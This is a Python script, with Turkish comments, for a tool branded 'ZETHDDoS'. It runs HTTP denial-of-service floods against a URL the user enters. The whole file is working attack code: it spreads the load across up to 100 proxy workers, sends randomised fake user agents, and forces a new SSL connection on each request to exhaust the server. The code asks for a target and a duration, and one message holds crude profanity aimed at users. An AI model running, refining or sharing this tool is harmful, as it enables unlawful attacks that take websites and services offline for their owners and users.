import asyncio
import aiohttp
from fake_useragent import UserAgent
import random
import time
import socket
import ssl
import logging
import urllib3

# Loglama ayarı
logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(message)s')

class ZETHDDoSEliteFixed:
    def __init__(self, target_url, proxies_file="proxies.txt", duration=60, num_proxies=5):
        self.target_url = target_url
        self.proxies_file = proxies_file
        self.duration = duration
        self.num_proxies = num_proxies
        self.proxy_list = []
        self.load_proxies()
        
        # Fake User-Agent
        self.ua = UserAgent()
        
        # Hedef bilgilerini parse et
        self.host = target_url.replace("https://", "").replace("http://", "").split(":")[0]
        self.port = 443 if "https" in target_url else 80
        self.path = "/"
        if ":" in target_url.split("//")[1]:
            self.host = target_url.split("//")[1].split(":")[0]
            try:
                self.port = int(target_url.split("//")[1].split(":")[1].split("/")[0])
            except:
                self.port = 443 if "https" in target_url else 80
        
        self.path = "/" + "/".join(target_url.split("//")[1].split("/")[1:]) if "/" in target_url.split("//")[1].split("/")[1:] else "/"

    def load_proxies(self):
        try:
            with open(self.proxies_file, 'r') as f:
                self.proxy_list = [line.strip() for line in f if line.strip()]
            # Eğer proxy sayısı istenen sayidan azsa, listeyi tekrar et
            while len(self.proxy_list) < self.num_proxies:
                self.proxy_list.extend(self.proxy_list)
            self.proxy_list = self.proxy_list[:self.num_proxies]
            
            print(f" {len(self.proxy_list)} proxy yüklendi.")
        except FileNotFoundError:
            print("⚠ Uyarı: proxies.txt bulunamadı. Direkt modda çalışacak Hatalı Çalışırsa Dcde ağlama ananı sikerim.")
            self.proxy_list = [""] * self.num_proxies

    async def http_flood_with_ssl(self, session, proxy=None):
        """
        SSL ile birlikte HTTP Flood.
        Her istekte yeni bir SSL bağlantısı kurulur, bu da sunucunun SSL işleme kapasitesini zorlar.
        """
        headers = {
            "User-Agent": self.ua.random,
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.5",
            "Accept-Encoding": "gzip, deflate, br",
            "Connection": "keep-alive",
            "Cache-Control": "max-age=0",
            "Upgrade-Insecure-Requests": "1",
            "DNT": "1",
            "Sec-Fetch-Dest": "document",
            "Sec-Fetch-Mode": "navigate",
            "Sec-Fetch-Site": "none",
            "Sec-Fetch-User": "?1",
            "TE": "trailers"
        }
        
        proxy_url = f"http://{proxy}" if proxy else None
        
        try:
            # Yeni bir connector oluşturarak her seferinde yeni bir bağlantı kurmayı sağla
            # Bu, sunucunun bağlantı havuzunu doldurur
            connector = aiohttp.TCPConnector(limit=1, limit_per_host=1, force_close=True)
            
            async with aiohttp.ClientSession(connector=connector) as local_session:
                # timeout'u kısa tut, böylece sunucu beklemek zorunda kalmaz ve yeni isteklere geçer
                async with local_session.get(self.target_url, headers=headers, proxy=proxy_url, timeout=aiohttp.ClientTimeout(total=5)) as response:
                    pass
        except Exception:
            pass

    async def run_proxy_worker(self, proxy, worker_id):
        """
        Her proxy için ayrı bir worker fonksiyonu.
        Belirli bir süre boyunca 0.1 saniye aralıklarla istek atar.
        """
        print(f"ZethDDoS {worker_id + 1} (Proxy: {proxy}) başlatıldı.")
        
        start_time = time.time()
        request_count = 0
        
        while True:
            elapsed = time.time() - start_time
            if elapsed >= self.duration:
                break
            
            try:
                await self.http_flood_with_ssl(None, proxy)
                request_count += 1
            except Exception as e:
                pass
            
            # 0.1 saniye bekle
            await asyncio.sleep(0.1)
        
        end_time = time.time()
        total_time = end_time - start_time
        rps = request_count / total_time if total_time > 0 else 0
        
        print(f" ZethDDoS {worker_id + 1} ({proxy}) durdu. Toplam İstek: {request_count}, RPS: {rps:.2f}")

    async def attack(self):
        """Ana saldırı yöneticisi."""
        print("="*50)
        print("   ZETHDDoS Free User -")
        print("="*50)
        print(f" Hedef: {self.target_url}")
        print(f" Proxy Sayısı: {len(self.proxy_list)}")
        print(f"⏱ Süre: {self.duration} saniye")
        print(f"⏱ İstek Aralığı: 0.1 saniye")
        print(f" Mod: Ücretsiz Kullanıcı Modu")
        print("-" * 50)
        
        # Tüm proxyleri eş zamanlı başlat
        tasks = []
        for i, proxy in enumerate(self.proxy_list):
            tasks.append(asyncio.create_task(self.run_proxy_worker(proxy, i)))
        
        # Tüm görevleri tamamla
        await asyncio.gather(*tasks)
        
        print("\n" + "="*50)
        print(" Saldırı Tamamlandı!")
        print("="*50)

def main():
    print("="*50)
    print("   ZETHDDoS")
    print("="*50)
    
    target = input("Hedef URL girin (örn: https://example.com): ").strip()
    if not target.startswith("http"):
        target = "https://" + target
    
    try:
        duration = int(input("Saldırı süresi (saniye): "))
    except ValueError:
        duration = 60
        
    ddos = ZETHDDoSEliteFixed(target, duration=duration, num_proxies=100)
    asyncio.run(ddos.attack())

if __name__ == "__main__":
    main()
